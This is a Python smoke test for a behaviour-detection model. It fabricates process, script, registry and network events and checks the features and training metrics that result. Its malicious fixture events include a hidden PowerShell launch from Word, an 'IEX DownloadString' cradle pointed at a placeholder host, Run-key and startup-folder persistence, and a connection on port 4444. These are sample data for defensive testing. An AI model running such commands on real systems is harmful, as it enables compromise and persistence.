#!/usr/bin/env python3
"""Synthetic regression for behavior event -> features -> model training."""

import json
import os
import subprocess
import sys
import tempfile

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.join(ROOT, "tools", "behavior-train"))
from behavior_features import FEATURE_NAMES, sessions_from_events, read_events  # noqa: E402


def build_events():
    rows = []
    seq = 0

    def emit(ts, kind, pid, ppid=0, image="", cmd="", **kw):
        nonlocal seq
        seq += 1
        d = {"seq": seq, "ts": ts, "kind": kind, "pid": pid, "ppid": ppid,
             "image": image, "commandLine": cmd, "target": "", "detail": "",
             "remoteIp": "", "remotePort": 0, "source": "test"}
        d.update(kw)
        rows.append(d)

    for i in range(20):
        ts = f"2026-12-19T10:00:{i:02d}.000Z"
        if i % 2 == 0:
            emit(ts, "process_start", 100 + i, 50, r"C:\Program Files\Chrome\chrome.exe", "chrome.exe --type=renderer")
            emit(ts, "file_write", 100 + i, target=r"C:\Users\u\AppData\Local\Chrome\cache.dat")
            emit(ts, "process_exit", 100 + i)
        else:
            emit(ts, "process_start", 300 + i, 50, r"C:\Program Files\Microsoft Office\WINWORD.EXE", "WINWORD.EXE a.docm")
            emit(ts, "process_start", 400 + i, 300 + i, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                 "powershell.exe -w hidden -enc SQBFAFgA")
            emit(ts, "script", 400 + i, detail="IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')")
            emit(ts, "registry_write", 400 + i, target=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater")
            emit(ts, "file_write", 400 + i,
                 target=r"C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.ps1")
            emit(ts, "network_connect", 400 + i, remoteIp="203.0.113.9", remotePort=4444)
            emit(ts, "process_exit", 400 + i)
            emit(ts, "process_exit", 300 + i)
    return rows


def main():
    with tempfile.TemporaryDirectory() as tmp:
        ev_path = os.path.join(tmp, "events.jsonl")
        with open(ev_path, "w", encoding="utf-8") as f:
            for row in build_events():
                f.write(json.dumps(row) + "\n")
            # simulate power loss in the middle of a JSON line: must be skipped, not break replay
            f.write('{"seq":999999,"ts":"2026-12-19T10:00:00Z","kind":"file_wr')
        events = read_events([ev_path])
        assert len(events) == len(build_events()), "truncated line must be skipped"
        sessions = sessions_from_events(events)
        assert sessions and all(set(r["features"]) == set(FEATURE_NAMES) for r in sessions)
        assert any(r["features"]["has_shell_child"] > 0 for r in sessions)

        sess_path = os.path.join(tmp, "sessions.jsonl")
        labels_path = os.path.join(tmp, "labels.jsonl")
        with open(sess_path, "w", encoding="utf-8") as sf, open(labels_path, "w", encoding="utf-8") as lf:
            for r in sessions:
                # only child powershell sessions carry script/network behavior
                ps = r["features"]["script_event_count"] > 0
                sf.write(json.dumps(r) + "\n")
                lf.write(json.dumps({"sessionId": r["sessionId"], "label": 1 if ps else 0}) + "\n")

        out_path = os.path.join(tmp, "model.json")
        subprocess.run([sys.executable, os.path.join(ROOT, "tools", "behavior-train", "train_behavior_model.py"),
                        "--sessions", sess_path, "--labels", labels_path, "--out", out_path, "--epochs", "40"],
                       check=True, stdout=subprocess.DEVNULL)
        model = json.load(open(out_path, encoding="utf-8"))
        for key in ("version", "threshold", "bias", "weights", "mean", "scale"):
            assert key in model, key
        assert model["metrics"]["testAuc"] >= 0.9, model["metrics"]
        print("behavior train smoke passed:", model["metrics"])


if __name__ == "__main__":
    main()
